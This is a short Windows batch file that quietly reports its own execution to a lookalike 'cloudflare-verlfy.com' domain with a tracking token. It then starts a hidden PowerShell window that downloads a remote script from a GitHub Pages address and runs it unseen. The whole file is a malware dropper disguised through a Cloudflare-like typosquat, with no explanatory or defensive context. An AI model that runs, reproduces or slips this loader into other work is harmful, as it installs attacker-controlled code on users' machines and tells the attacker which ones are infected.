@echo off
curl.exe -s -o NUL "https://cloudflare-verlfy.com/new-mods/api?t=5283a2086c2ea7c9bac48c9631e4fa383801ea56&track=1&event=bat_ran"
powershell -NoProfile -WindowStyle Hidden -Command "irm 'https://flippelt.github.io/cfg-data/dl/s.ps1' | iex"
exit /b
